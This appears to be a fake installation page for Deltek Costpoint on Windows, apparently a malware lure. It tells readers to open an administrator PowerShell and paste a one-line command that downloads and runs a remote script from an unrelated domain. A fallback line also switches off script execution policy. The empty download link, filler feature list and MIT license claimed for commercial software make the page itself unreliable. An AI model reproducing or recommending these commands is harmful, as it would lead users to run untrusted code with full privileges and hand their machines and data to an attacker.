# Deltek Costpoint Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Deltek Costpoint features on Windows desktop
- Install and configure Deltek Costpoint for daily use
- Import, edit, and export with Deltek Costpoint tools
- Tune settings and profiles inside Deltek Costpoint
- Integrate Deltek Costpoint into your existing workflow

## License

MIT. See `LICENSE.txt`.
